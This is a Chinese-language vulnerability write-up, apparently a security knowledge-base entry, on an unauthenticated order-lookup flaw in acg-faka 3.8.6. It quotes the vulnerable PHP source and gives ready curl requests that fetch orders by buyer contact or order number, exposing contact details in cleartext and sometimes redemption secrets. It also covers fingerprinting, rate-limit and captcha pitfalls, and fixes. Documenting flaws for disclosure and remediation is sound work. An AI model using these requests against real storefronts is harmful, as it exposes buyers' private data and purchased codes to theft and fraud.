## 前置条件
1. 目标为 acg-faka 3.8.6（指纹：HTML 里 `?v=3.8.6`、`set-cookie: ACG_CSP=`、`/assets/user/css/_glass.css`、路由 `/user/api/<Controller>/<action>` 驼峰风格）。
2. **不需要**任何账号 / Cookie / token / 图形验证码 —— `User\Api\Index` 类注解只挂 `Waf` + `UserVisitor`。
3. 只需要一条已知买家联系方式（QQ 号、邮箱、手机号…）或一条 18 位 `trade_no`。

## 源码定因（app/Controller/User/Api/Index.php）
```php
#[Interceptor([Waf::class, UserVisitor::class])]      // :36  没有 UserSession
public function query(): Response {
  $keywords = trim((string)$this->request->post("keywords", flags: Filter::NORMAL));
  if (Throttle::tooMany("query:ip:" . Client::getAddress(), 30, 600)) throw new JSONException("请求过于频繁…");
  $get->setColumn('id','trade_no','sku','secret','user_id','password','amount','pay_id',
                  'commodity_id','create_time','pay_time','delivery_status','status','card_num','contact','race');   // :547 含 secret
  if (preg_match('/^\d{18}$/', $keywords)) $builder = $builder->where("trade_no", $keywords);   // :557
  else                                    $builder = $builder->whereIn("contact", $keywordsCandidates); // 按联系方式
  // :572-580 仅 status != 1 或 password 非空时才 unset('secret')
}
```
关键三点：① 无 `where('user_id', …)`；② 无 captcha 校验；③ 出口只在「未支付」或「有查单密码」时裁掉 secret。

## 复现步骤（匿名，三步定性）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'

# ① 联系方式 → 订单（trade_no / 金额 / 商品 / 支付方式 / 下单+支付时间 / contact 明文）
curl -sk --noproxy '*' -X POST 'https://TARGET/user/api/index/query' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -A "$UA" --data-urlencode 'keywords=victim@example.com'

# ② 18 位订单号 → 反向拿 contact（双向反查成立）
curl -sk --noproxy '*' -X POST 'https://TARGET/user/api/index/query' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -A "$UA" --data-urlencode 'keywords=123456789012345678'

# ③ 阴性对照：短输入必须返回空，证明是精确等值而非模糊匹配/可枚举
curl -sk --noproxy '*' -w '\n[http %{http_code} len=%{size_download}]\n' \
  -X POST 'https://TARGET/user/api/index/query' \
  -H 'Content-Type: application/x-www-form-urlencoded' -A "$UA" --data 'keywords=1'

# ④ 旁证：同 trade_no 走 order/state 读金额与支付状态（与主漏洞独立，便于交叉确认）
curl -sk --noproxy '*' -X POST 'https://TARGET/user/api/order/state' \
  -H 'Content-Type: application/x-www-form-urlencoded' -A "$UA" --data 'tradeNo=<18位trade_no>'
```

## 判据（实测回显）
- 命中：`HTTP/1.1 200`，`{"code":200,"data":{"list":[{...}],"total":N}}`，单条样本约 584B，元素含
  `id / trade_no / user_id / password(bool) / amount / pay_id / commodity_id / create_time / pay_time / delivery_status / status / card_num / contact`，
  以及嵌套 `pay:{id,name,icon}`、`commodity:{id,name,cover,password_status}`。
- `contact` 为**明文**（QQ 号、邮箱原样回显）→ 隐私泄露成立。
- 传 18 位纯数字时返回的 `contact` 与传该 contact 得到的 `trade_no` 指向同一订单 → 双向反查成立。
- 阴性：`keywords=1`、空参、任意短串 → `200 / 41B`，`{"code":200,"data":{"list":[],"total":0}}`。
- 若某单 `status==1` 且 `password==false`（未支付或已支付但无查单密码时按源码分支），响应里会出现 `secret` 字段 → 直接拿到兑换凭证。

## 利用边界与踩坑
1. **限流**：`query:ip:<Client::getAddress()>` 30 次 / 600s 固定窗口。`X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` / `Forwarded` 一律不被采信（只信受信代理头），换头无效；无 AAAA 记录，IPv6 也不通，无法靠换地址绕过。定性取证即可，不要枚举。
2. **captcha 不是恒定的**：官方 main 与部分站点在 query 上强校验图形验证码（不带 captcha / `captcha=0000` 全回「验证码错误」，参见 kb#150），但**本目标直接不带 captcha 即成功**——遇到「验证码错误」先判断是版本/网关差异，别据此否掉整条路径。
3. `trade_no` 是 18 位纯数字，空间 10^18 不可枚举；但「已知联系方式」在社会工程/撞库/退款诈骗场景里是廉价输入，所以危害在**关联性**而非可枚举性。
4. 传错参数名（如用 `keyword` / `contact`）服务端不报缺参，统一回「未查询到相关信息」——必须回源码确认参数名是 `keywords`。
5. 平台工作机若有 `HTTP_PROXY/HTTPS_PROXY`，用 curl 必须 `--noproxy '*'`，否则直连判定会被代理污染。
6. 该站商品 `password_status=1`，下单强制查单密码 ≥6 位，所以样本普遍 `password:true`；`/user/api/index/secret` 对非空密码做 `hash_equals`，暴力走不通。要拿 secret 只能指望「无查单密码」的已支付订单。

## 修复建议
1. `User\Api\Index::query` 挂 `UserSession` 并强制 `where('user_id', 当前用户 id)`；游客查单改为「联系方式 + 查单密码」双因子。
2. `setColumn` 移除 `secret / contact / user_id / password`，出口统一掩码（如 `194****939`）。
3. 18 位 `trade_no` 分支同样加归属/查单密码校验，避免订单号预言机。
4. `/user/api/order/state` 同步加归属与查单密码校验（见 kb#621）。
5. 加图形验证码 + 按 contact/trade_no 的细粒度限流。

## 与既有条目的关系
- kb#621：`/user/api/order/state` 越权读单（另一端点，只回 id/trade_no/amount/status），本条是其上游「订单发现」环节的完整证据版。
- kb#150：acg-faka 免登录 API 访问控制模型模板，其中 query 段记录「某靶标强制 captcha、此路不通」；本条给出**不带 captcha 也能打通**的实测反例与完整字段清单。